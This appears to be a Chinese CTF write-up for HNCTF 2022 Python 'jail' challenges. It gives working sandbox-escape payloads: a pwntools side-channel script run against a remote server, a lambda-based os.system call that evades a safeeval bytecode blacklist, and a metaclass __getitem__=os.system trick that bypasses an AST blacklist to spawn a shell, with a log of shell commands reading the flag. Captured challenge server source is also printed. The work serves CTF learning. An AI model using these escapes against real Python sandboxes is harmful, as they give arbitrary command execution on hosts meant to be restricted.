## [WEEK2]tyPe Ch@nnEl

个人感觉是最巧妙的一题！果然测信道还得是测信道

题目只给了一个type的方法，但是在python中，type就是万物，所以可以构造出大部分的数据类型

```python
str = type(str(0))
list = type(type(flag).mro())(flag)
bytes = type(flag.encode())
bool = type(flag.istitle())
int = type(flag.find(flag))
tuple = type(flag.partition(flag))
```

我这里是恰好看到了字符串有一个`index()`的方法，如果字符串中存在某个字符，就返回该字符下标，反之`报错`

更具报错这个特性来侧信道判断数据是啥

然后`bytes`有一个方法叫作`hex()`，可以将字符转成hex形式的字符串

于是我的侧信道的思路就是

- 先将flag转为`list`，然后`pop()`出来每一个位置的字符、
- 获取该字符后，转为`bytes`类型，调用`hex()`方法，获取字符串
- hex得到的字符串一定是`0-f`的
- 我们可以用`str(0)`到`str(9)`构造`0~9`的字符串
- 通过hex后的字符的`index(str(7))`这样的方法来判断这个字符的第一位是否有7，第二位是否有7
- 当然，这样的到的判断是不完整的，因为缺少了`a~f`的字符，但是通过上面的方法还是可以获得一些已知的flag的
- 通过部分已知的flag的转化，例如调用hex取第2位，可以获取剩下的`a-e`的字符串
- 至此，还不确定的字符只剩下了`f`，就可以推断出所有的flag值

我的测试脚本如下，一共测了8次，加起来一共花费了30多分钟，主要是思考时间考虑了大概2小时才想到如何使用，以前根本没接触过这种转换，不得不感慨py的牛逼！

```python
from pwn import *

import warnings
warnings.filterwarnings("ignore")

context.timeout = 2
# context.log_level = "debug"
logging.disable(logging.ERROR)
logging.disable(logging.CRITICAL)

# (type(type(flag).mro())((((type(type(flag).mro())(flag)).pop(0).encode()).hex()))).pop(0).index((type(flag))(0))
def test1():
    """首次测试
    list(list(flag).pop(?).encode().hex()).pop(?).index(str(?))
    """
    flag = ""
    for i in range(24):
        c = "0x"
        for two in range(2):
            for j in range(10):
                io = remote("1.14.71.254", 28787)
                payload = f"(type(type(flag).mro())((((type(type(flag).mro())(flag)).pop({i+7}).encode()).hex()))).pop({two}).index((type(flag))({j}))"

                io.sendlineafter("Payload:", payload)
                if b"class" in io.recvline():
                    # 执行成功
                    print(f"flag[{i}] 的第 {two} 位是 {j}")
                    c += str(j)
                io.close()
        if len(c) == 4:
            flag += chr(int(c, 16))
        else:
            flag += "?"
    print("flag --> ", flag)

def test2():
    """测试是否包含n或者N
    list(flag).pop(?).index('n')
    list(flag).pop(?).index('N')
    """
    flag = ""
    for i in range(24):
        n = "(type(type(flag).mro())(flag)).pop(0).lower()"
        N = "(type(type(flag).mro())(flag)).pop(0).upper()"
        c = "?"
        for x in [n, N]:
            io = remote("1.14.71.254", 28787)
            payload = f"(type(type(flag).mro())(flag)).pop({i+7}).index({x})"
            io.sendlineafter("Payload:", payload)
            if b"class" in io.recvline():
                # 执行成功
                print(f"flag[{i}] == '{x}'")
                if x == n:
                    c = "n"
                else:
                    c = "N"

            io.close()
        flag += c
    print(flag)

def test3():
    """测试尾部是否是 }
    list(flag).pop(?).index('}')
    """
    flag = ""
    for i in range(24):
        last = "(type(type(flag).mro())(flag)).pop()"
        payload = f"(type(type(flag).mro())(flag)).pop({i+7}).index({last})"
        io = remote("1.14.71.254", 28787)
        io.sendlineafter("Payload:", payload)
        if b"class" in io.recvline():
            flag += "}"
        else:
            flag += "?"
        io.close()
    print(flag)

def test4():
    """测试尾巴是a的
    list(list(flag).pop(?).encode().hex()).pop(?).index(str(?))
    """
    for i in range(24):
        a = "(type(type(flag).mro())(flag)).pop(12).lower()"
        io = remote("1.14.71.254", 28787)
        payload = f"(type(type(flag).mro())((((type(type(flag).mro())(flag)).pop({i+7}).encode()).hex()))).pop(1).index({a})"

        io.sendlineafter("Payload:", payload)
        if b"class" in io.recvline():
            # 执行成功
            print(f"flag[{i}] 的第 2 位是 a")
        io.close()

def test5():
    """测试尾巴是b的"""
    for i in range(24):
        b = "type(type(flag).mro())(type(type(flag).mro())(flag).pop(6).encode().hex()).pop()"
        payload = f"(type(type(flag).mro())((((type(type(flag).mro())(flag)).pop({i+7}).encode()).hex()))).pop().index({b})"
        io = remote("1.14.71.254", 28787)
        io.sendlineafter("Payload:", payload)
        if b"class" in io.recvline():
            # 执行成功
            print(f"flag[{i+7}] 的第 2 位是 b")
        io.close()

def test6():
    """测试尾巴是c"""
    for i in range(24):
        c = "(type(type(flag).mro())(flag)).pop(11).lower()"
        payload = f"(type(type(flag).mro())((((type(type(flag).mro())(flag)).pop({i+7}).encode()).hex()))).pop().index({c})"
        io = remote("1.14.71.254", 28787)
        io.sendlineafter("Payload:", payload)
        if b"class" in io.recvline():
            # 执行成功
            print(f"flag[{i+7}] 的第 2 位是 c")
        io.close()

def test7():
    """测试尾巴是d"""
    for i in range(24):
        d = "type(type(flag).mro())(type(type(flag).mro())(flag).pop().encode().hex()).pop()"
        payload = f"(type(type(flag).mro())((((type(type(flag).mro())(flag)).pop({i+7}).encode()).hex()))).pop().index({d})"
        io = remote("1.14.71.254", 28787)
        io.sendlineafter("Payload:", payload)
        if b"class" in io.recvline():
            # 执行成功
            print(f"flag[{i+7}] 的第 2 位是 d")
        io.close()

def test8():
    """测试尾巴是e"""
    for i in range(24):
        e = "type(type(flag).mro())(type(type(flag).mro())(flag).pop(0).encode().hex()).pop()"
        payload = f"(type(type(flag).mro())((((type(type(flag).mro())(flag)).pop({i+7}).encode()).hex()))).pop().index({e})"
        io = remote("1.14.71.254", 28787)
        io.sendlineafter("Payload:", payload)
        if b"class" in io.recvline():
            # 执行成功
            print(f"flag[{i+7}] 的第 2 位是 e")
        io.close()

test8()

"""
最后就剩f没测了，只能是f结尾，所有剩下的都是0x5f，也就是下划线_
"""

"""
NSSCTF{y0u?cAn?l3@A?mE?S0?c0?l}

NSSCTF{y0u_cAn_l3@A_mE_S0_c0ol}

凑齐了 a b c d e，剩下一个f不用测了
flag[12].lower() = 'a'
list(flag[6].encode().hex()).pop() = 'b'
flag[11] = 'c
list(flag[-1].encode().hex()).pop() = 'd'
list(flag[0].encode().hex()).pop() = 'e'

第一次测试判断两位，有些第二位是大于a的
flag[10] = 5? --> _
flag[14] = 5?
flag[15] = 6c
flag[19] = 5?
flag[20] = 6d --> m
flag[22] = 5?
flag[25] = 5?
flag[28] = 6?
flag[29] = 6c
"""

"""
空白师傅的一行代码，tql
type(type(flag).mro())(type(type(flag).mro())(flag).pop({i}).encode()).remove({guess})
"""
```

## [WEEK3]s@Fe safeeval(JAIL)

盲pwn，nc上去给了部分代码

```bash
Terminal features will not be available.  Consider setting TERM variable to your current terminal name (or xterm).

              ______                __                     _
        ____ |  ____|              / _|                   | |
  ___  / __ \| |__ ___   ___  __ _| |_ ___  _____   ____ _| |
 / __|/ / _` |  __/ _ \ / __|/ _` |  _/ _ \/ _ \ \ / / _` | |
 \__ \ | (_| | | |  __/ \__ \ (_| | ||  __/  __/\ V / (_| | |
 |___/\ \__,_|_|  \___| |___/\__,_|_| \___|\___| \_/ \__,_|_|
       \____/

Turing s@Fe mode: on
Black List:

    [
        'POP_TOP','ROT_TWO','ROT_THREE','ROT_FOUR','DUP_TOP',
        'BUILD_LIST','BUILD_MAP','BUILD_TUPLE','BUILD_SET',
        'BUILD_CONST_KEY_MAP', 'BUILD_STRING','LOAD_CONST','RETURN_VALUE',
        'STORE_SUBSCR', 'STORE_MAP','LIST_TO_TUPLE', 'LIST_EXTEND', 'SET_UPDATE',
        'DICT_UPDATE', 'DICT_MERGE','UNARY_POSITIVE','UNARY_NEGATIVE','UNARY_NOT',
        'UNARY_INVERT','BINARY_POWER','BINARY_MULTIPLY','BINARY_DIVIDE','BINARY_FLOOR_DIVIDE',
        'BINARY_TRUE_DIVIDE','BINARY_MODULO','BINARY_ADD','BINARY_SUBTRACT','BINARY_LSHIFT',
        'BINARY_RSHIFT','BINARY_AND','BINARY_XOR','BINARY_OR','MAKE_FUNCTION', 'CALL_FUNCTION'
    ]

some code:

    import os
    import sys
    import traceback
    import pwnlib.util.safeeval as safeeval
    input_data = input('> ')
    print(expr(input_data))
    def expr(n):
        if TURING_PROTECT_SAFE:
            m = safeeval.test_expr(n, blocklist_codes)
            return eval(m)
        else:
            return safeeval.expr(n)
```

对比`pwnlib.util.safeeval`中的代码，可以看到blacklist多了两个可以执行的opcode

- MAKE_FUNCTION
- CALL_FUNCTION

很显然出题人想让我们执行函数调用/编写

第一时间能想到的是`lambda`，但是我们申明了lambda之后如何执行，其实直接调用就行了

（我第一时间居然是想到f-string去执行lambda，后来直接提示opcode中的`FORMAT_VALUE`不被允许，但是其实lambda函数直接加上`()`就可以被调用了）

所以最后的payload就是

```python
(lambda:os.system('cat flag'))()
```

## [WEEK3]calc_jail_beginner_level6(JAIL) & [HNCTF 2022 WEEK3]calc_jail_beginner_level6.1(JAIL)

[看网上一个wp搞来的](https://ctftime.org/writeup/28286)

从某种方面而言，这也是一种hook

最后交完flag趴了下源码：

```python
import sys

def my_audit_hook(my_event, _):
    WHITED_EVENTS = set({"builtins.input", "builtins.input/result", "exec", "compile"})
    if my_event not in WHITED_EVENTS:
        raise RuntimeError("Operation not permitted: {}".format(my_event))

def my_input():
    dict_global = dict()
    while True:
        try:
            input_data = input("> ")
        except EOFError:
            print()
            break
        except KeyboardInterrupt:
            print("bye~~")
            continue
        if input_data == "":
            continue
        try:
            complie_code = compile(input_data, "<string>", "single")
        except SyntaxError as err:
            print(err)
            continue
        try:
            exec(complie_code, dict_global)
        except Exception as err:
            print(err)

def main():
    WELCOME = """
  _                _                           _       _ _   _                _   __
 | |              (_)                         (_)     (_) | | |              | | / /
 | |__   ___  __ _ _ _ __  _ __   ___ _ __     _  __ _ _| | | | _____   _____| |/ /_
 | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__|   | |/ _` | | | | |/ _ \ \ / / _ \ | '_ \
 | |_) |  __/ (_| | | | | | | | |  __/ |      | | (_| | | | | |  __/\ V /  __/ | (_) |
 |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|      | |\__,_|_|_| |_|\___| \_/ \___|_|\___/
              __/ |                          _/ |
             |___/                          |__/

  """

    CODE = """
  dict_global = dict()
    while True:
      try:
          input_data = input("> ")
      except EOFError:
          print()
          break
      except KeyboardInterrupt:
          print('bye~~')
          continue
      if input_data == '':
          continue
      try:
          complie_code = compile(input_data, '<string>', 'single')
      except SyntaxError as err:
          print(err)
          continue
      try:
          exec(complie_code, dict_global)
      except Exception as err:
          print(err)
  """

    print(WELCOME)

    print("Welcome to the python jail")
    print("Let's have an beginner jail of calc")
    print("Enter your expression and I will evaluate it for you.")
    print(
        "White list of audit hook ===> builtins.input,builtins.input/result,exec,compile"
    )
    print("Some code of python jail:")
    print(CODE)
    my_input()

if __name__ == "__main__":
    sys.addaudithook(my_audit_hook)
    main()
```

## [WEEK3]calc_jail_beginner_level7(JAIL)

ban了一些东西，转为ast后不能含有如下的东西

> Import,ImportFrom,Call,Expr,Add,Lambda,FunctionDef,AsyncFunctionDef,Sub,Mult,Div,Del

不能import不能call，想到了之前学py面向对象用到的一个魔术方法`metaclass`

推荐看一篇文章 [Python进阶——详解元类，metaclass的原理和用法](https://zhuanlan.zhihu.com/p/149126959)

看完如果没看懂，多看几次，其中学到的一个比较重要的点：

- 可以通过`metaclass`给类添加属性

![image-20221018141253242](./images/02.webp)

举一反三，我们可以添加类的属性，是不是可以`修改`？

假设我们可以将一个类的某一个属性修改为`os.system`这样的函数，那么我们调用的时候就可以直接执行了

所以我们需要一个可以传入字符串的属性，而`__getitem__`完美符合

`__getitem__`原本是用来取列表或者字典的值的一个属性，如果我们将一个类的`__getitem__`改为`os.system`，那么是不是可以执行shell了？

举一个简单的例子

```python
import os

class WOOD():
    pass
WOOD.__getitem__=os.system
WOOD()['ls']
```

运行后我们可以发现执行了`ls`

但是仅仅是这样，在这一题是不够的，如果我们将上述代码转为AST开查看，会发现带有了`Call`和`Expr`

```python
import ast

src='''
import os

class WOOD():
    pass
WOOD.__getitem__=os.system
WOOD()['ls']
'''
ast_node = ast.parse(src, "test", mode="exec")
print(ast.dump(ast_node))

"""
Module(body=[Import(names=[alias(name='os', asname=None)]), ClassDef(name='WOOD', bases=[], keywords=[], body=[Pass()], decorator_list=[]), Assign(targets=[Attribute(value=Name(id='WOOD', ctx=Load()), attr='__getitem__', ctx=Store())], value=Attribute(value=Name(id='os', ctx=Load()), attr='system', ctx=Load()), type_comment=None), Expr(value=Subscript(value=Call(func=Name(id='WOOD', ctx=Load()), args=[], keywords=[]), slice=Index(value=Constant(value='ls', kind=None)), ctx=Load()))], type_ignores=[])
"""
```

首先聊聊如何规避`Expr`，这个简单，给执行的东西赋值就行，也就是要将起存储起来

```python
tmp = WOOD()['ls']
```

但是如何绕过`Call`？因为这里调用了`WOOD()`所以肯定是不行的

这个时候`metaclass`就派上用场了，我们可以指定一个类的`__getitem__==os.system`，使用mateclass可以让类拥有属性，而不是类生成的对象具有这个属性，这样我们就不用调用实例化类的`Call`，从而绕过`Call`

最终我的payload是:（远程源码里直接import os了，fuzz出来的

```python
class WOOD(type):
    __getitem__=os.system
class WHALE(metaclass=WOOD):
    pass
tmp = WHALE['sh']
```

```bash
woodwhale@win10  E:\myworks\vscode_workspace\python_workspace -> nc 43.143.7.127 28496
TERM environment variable not set.

    _       _ _   _                _                         _                _ ______
   (_)     (_) | | |              (_)                       | |              | |____  |
    _  __ _ _| | | |__   ___  __ _ _ _ __  _ __   ___ _ __  | | _____   _____| |   / /
   | |/ _` | | | | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__| | |/ _ \ \ / / _ \ |  / /
   | | (_| | | | | |_) |  __/ (_| | | | | | | | |  __/ |    | |  __/\ V /  __/ | / /
   | |\__,_|_|_| |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|    |_|\___| \_/ \___|_|/_/
  _/ |                        __/ |
 |__/                        |___/

=================================================================================================
==           Welcome to the calc jail beginner level7,It's AST challenge                       ==
==           Menu list:                                                                        ==
==             [G]et the blacklist AST                                                         ==
==             [E]xecute the python code                                                       ==
==             [Q]uit jail challenge                                                           ==
=================================================================================================
e
Pls input your code: (last line must contain only --HNCTF)
class WOOD(type):
    __getitem__=os.system
class WHALE(metaclass=WOOD):
    pass
tmp = WHALE['sh']
--HNCTF
check is passed!now the result is:
sh: 0: can't access tty; job control turned off
$ ls
flag  server.py
$ cat flag
flag=NSSCTF{a32c2d40-bc14-409f-995d-516c9320a988}
```

趴了下源码，可以分析学习学习

```python
import ast
import sys
import os

WELCOME = '''

    _       _ _   _                _                         _                _ ______
   (_)     (_) | | |              (_)                       | |              | |____  |
    _  __ _ _| | | |__   ___  __ _ _ _ __  _ __   ___ _ __  | | _____   _____| |   / /
   | |/ _` | | | | '_ \ / _ \/ _` | | '_ \| '_ \ / _ \ '__| | |/ _ \ \ / / _ \ |  / /
   | | (_| | | | | |_) |  __/ (_| | | | | | | | |  __/ |    | |  __/\ V /  __/ | / /
   | |\__,_|_|_| |_.__/ \___|\__, |_|_| |_|_| |_|\___|_|    |_|\___| \_/ \___|_|/_/
  _/ |                        __/ |
 |__/                        |___/

'''

def verify_ast_secure(m):
  for x in ast.walk(m):
    match type(x):
      case (ast.Import|ast.ImportFrom|ast.Call|ast.Expr|ast.Add|ast.Lambda|ast.FunctionDef|ast.AsyncFunctionDef|ast.Sub|ast.Mult|ast.Div|ast.Del):
        print(f"ERROR: Banned statement {x}")
        return False
  return True

def exexute_code(my_source_code):
  print("Pls input your code: (last line must contain only --HNCTF)")
  while True:
    line = sys.stdin.readline()
    if line.startswith("--HNCTF"):
      break
    my_source_code += line

  tree_check = compile(my_source_code, "input_code.py", 'exec', flags=ast.PyCF_ONLY_AST)
  if verify_ast_secure(tree_check):
    print("check is passed!now the result is:")
    compiled_code = compile(my_source_code, "input_code.py", 'exec')
    exec(compiled_code)
  print("Press any key to continue")
  sys.stdin.readline()

while True:
  os.system("clear")
  print(WELCOME)
  print("=================================================================================================")
  print("==           Welcome to the calc jail beginner level7,It's AST challenge                       ==")
  print("==           Menu list:                                                                        ==")
  print("==             [G]et the blacklist AST                                                         ==")
  print("==             [E]xecute the python code                                                       ==")
  print("==             [Q]uit jail challenge                                                           ==")
  print("=================================================================================================")
  ans = (sys.stdin.readline().strip()).lower()
  if ans == 'g':
     print("=================================================================================================")
     print("==        Black List AST:                                                                      ==")
     print("==                       'Import,ImportFrom,Call,Expr,Add,Lambda,FunctionDef,AsyncFunctionDef  ==")
     print("==                        Sub,Mult,Div,Del'                                                    ==")
     print("=================================================================================================")
     print("Press any key to continue")
     sys.stdin.readline()
  elif ans == 'e':
    my_source_code = ""
    exexute_code(my_source_code)
  elif ans == 'q':
    print("Bye")
    quit()
  else:
    print("Unknown options!")
    quit()
```
